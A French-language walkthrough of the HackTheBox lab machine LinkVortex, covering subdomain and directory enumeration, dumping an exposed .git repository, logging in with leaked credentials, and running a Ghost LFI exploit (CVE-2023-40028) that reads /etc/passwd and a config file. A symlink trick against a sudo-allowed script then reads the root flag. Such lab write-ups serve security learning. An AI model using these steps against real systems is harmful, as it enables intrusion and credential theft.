---
description: >-
  LinkVortex HackTheBox Easy Linux machine writeup covering Subdomain enumeration, Extracting Information from .git Directory (Git-Dumper), information leakage, and LFI exploitation (Ghost), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# LinkVortex HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/638" %}

{% hint style="warning" %}
**Skills:**

* Subdomain Enumeration
* Extracting Information from .git Directory (Git-Dumper)
* Information Leakage
* LFI Exploitation (Ghost)
* Abusing Sudo Privileges via Script (Double Symbolic Link)
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2594).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2595).png" alt=""><figcaption></figcaption></figure>

**Configuration du fichier /etc/hosts**

Nous ajoutons l'adresse IP de la cible à notre fichier `/etc/hosts` pour faciliter les résolutions DNS locales.

<figure><img src="../../../.gitbook/assets/image (2596).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 linkvortex.htb -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2597).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80)

<figure><img src="../../../.gitbook/assets/image (2598).png" alt=""><figcaption></figcaption></figure>

### **Port 80**

<figure><img src="../../../.gitbook/assets/{E29B337D-5425-4FF6-BD1D-313C611421AD}.png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 linkvortex.htb -oN targeted
```

<figure><img src="../../../.gitbook/assets/{22282BA5-7486-47EC-9FE7-8279FB952AF9}.png" alt=""><figcaption></figcaption></figure>

### **Reconnaissance des Répertoires**

```bash
wfuzz -c -t 100 --hc=404,301 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt http://linkvortex.htb/FUZZ/
```

<figure><img src="../../../.gitbook/assets/image (2599).png" alt=""><figcaption></figcaption></figure>

### Panel Admin - Ghost

<figure><img src="../../../.gitbook/assets/{BF446D05-0595-411B-B871-916B470B3D1C}.png" alt=""><figcaption></figcaption></figure>

### **Découverte d'un Sous-Domaine**

Nous recherchons des sous-domaines associés à `linkvortex.htb` en utilisant gobuster.

```bash
gobuster vhost -u http://linkvortex.htb --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100
```

Nous trouvons le sous-domaine `dev.linkvortex.htb`. Voici la commande pour effectuer cette recherche :

<figure><img src="../../../.gitbook/assets/image (2600).png" alt=""><figcaption></figcaption></figure>

Une fois le sous-domaine trouvé, nous l'ajoutons au fichier `/etc/hosts` pour faciliter l'accès :

<figure><img src="../../../.gitbook/assets/image (2601).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{51979BBD-7EA9-4B2C-9BE8-B4F0C65F4E51}.png" alt=""><figcaption></figcaption></figure>

#### **Recherche de Répertoires dans le Nouveau Sous-Domaine**

Nous effectuons une recherche des répertoires existants sur le sous-domaine `dev.linkvortex.htb` à l'aide de `gobuster` :

```bash
gobuster dir -u http://dev.linkvortex.htb/ -w /usr/share/SecLists/Discovery/Web-Content/common.txt -t 100
```

Nous découvrons le répertoire `.git`, ce qui pourrait indiquer un dépôt Git exposé.

<figure><img src="../../../.gitbook/assets/image (2602).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2603).png" alt=""><figcaption></figcaption></figure>

### **Extraction de Fichiers avec Git-Dumper**

Nous utilisons l'outil `git-dumper` pour extraire les fichiers du répertoire `.git` et les analyser :

```git
git-dumper http://dev.linkvortex.htb/.git .git
```

<figure><img src="../../../.gitbook/assets/image (2604).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2605).png" alt=""><figcaption></figcaption></figure>

Cela nous permet d'obtenir des fichiers sensibles, dont un fichier de test situé dans `ghost/core/test/regression/api/admin/authentication.test.js`, où nous trouvons un mot de passe :

<figure><img src="../../../.gitbook/assets/image (2606).png" alt=""><figcaption></figcaption></figure>

**Mot de passe trouvé :**

```parser
OctopiFociPilfer45
```

<figure><img src="../../../.gitbook/assets/image (2607).png" alt=""><figcaption></figcaption></figure>

### **Connexion au Panel Admin Ghost**

Avec ce mot de passe, nous tentons de nous connecter au panneau d'administration de Ghost en utilisant l'adresse email `admin@linkvortex.htb` :

* **Email** : `admin@linkvortex.htb`
* **Mot de passe** : `OctopiFociPilfer45`

<figure><img src="../../../.gitbook/assets/image (2608).png" alt=""><figcaption></figcaption></figure>

## Vulnerability GHost - LFI

{% embed url="https://github.com/0xyassine/CVE-2023-40028" %}

<figure><img src="../../../.gitbook/assets/image (2609).png" alt=""><figcaption></figcaption></figure>

> Lors du scan des ports, nous avons identifié que la version de Ghost utilisée (v5.58) est vulnérable à une vulnérabilité LFI (Local File Inclusion), identifiée par la CVE-2023-40028. Pour exploiter cette vulnérabilité, nous téléchargeons le script d'exploitation et modifions l'URL cible pour qu'elle pointe vers notre instance de Ghost.

<figure><img src="../../../.gitbook/assets/image (2610).png" alt=""><figcaption></figcaption></figure>

Voici la commande pour exécuter l'exploit :

```bash
./LFI.sh -u admin@linkvortex.htb -p OctopiFociPilfer45
```

Nous obtenons alors une shell et pouvons afficher des fichiers, comme `/etc/passwd`.

<figure><img src="../../../.gitbook/assets/{4FD8233F-F945-4791-8BDA-22CBE8CD9D87}.png" alt=""><figcaption></figcaption></figure>

**Accès à une Route Interne via LFI**

Dans le répertoire `.git`, nous avons repéré un fichier Docker qui nous fournit une route interne permettant d'accéder à une session : `/var/lib/ghost/config.production.json`.

<figure><img src="../../../.gitbook/assets/image (2611).png" alt=""><figcaption></figcaption></figure>

Nous utilisons LFI pour lister les fichiers et trouvons les identifiants d'un utilisateur nommé Bob :

<figure><img src="../../../.gitbook/assets/image (2612).png" alt=""><figcaption></figcaption></figure>

**Identifiants de Bob :**

* **Utilisateur** : `bob@linkvortex.htb`
* **Mot de passe** : `fibber-talented-worth`

Nous nous connectons à la machine cible en SSH en utilisant les identifiants de Bob :

### Flag user.txt :)

Nous utilisons le mot de passe `fibber-talented-worth` pour nous connecter et accédons au fichier `user.txt`, où nous trouvons le flag.

<figure><img src="../../../.gitbook/assets/image (2613).png" alt=""><figcaption></figcaption></figure>

## Flag root.txt :)

### SUDO - Clean\_synLink.sh

Nous recherchons une vulnérabilité permettant une élévation de privilèges. Nous découvrons un fichier avec des permissions SUID.

<figure><img src="../../../.gitbook/assets/image (2615).png" alt=""><figcaption></figcaption></figure>

#### **Analyse du Script de Nettoyage de Symlink**

> Nous analysons un script nommé `clean_symlink.sh`, qui vérifie si le fichier fourni en argument est un symlink pointant vers un fichier `.png`. Si le symlink pointe vers un fichier critique, le script le supprime. Sinon, il déplace le symlink dans le répertoire `/var/quarantined/`. Si la variable d'environnement `CHECK_CONTENT` est définie sur `true`, le script tente de lire le contenu du fichier.

Voici la commande pour créer les symlinks nécessaires à l'exploitation :

```bash
ln -s /root/root.txt flag.txt
ln -s /home/bob/flag.txt flag.png
```

Ensuite, nous exécutons le script avec la commande suivante pour obtenir le flag root :

```bash
sudo CHECK_CONTENT=true /usr/bin/bash /opt/ghost/clean_symlink.sh /home/bob/flag.png 
```

Nous obtenons ainsi le flag `root.txt`.

<figure><img src="../../../.gitbook/assets/image (2616).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{F6BA10D9-BB8B-4665-82C3-C660B5632C82}.png" alt="" width="524"><figcaption></figcaption></figure>
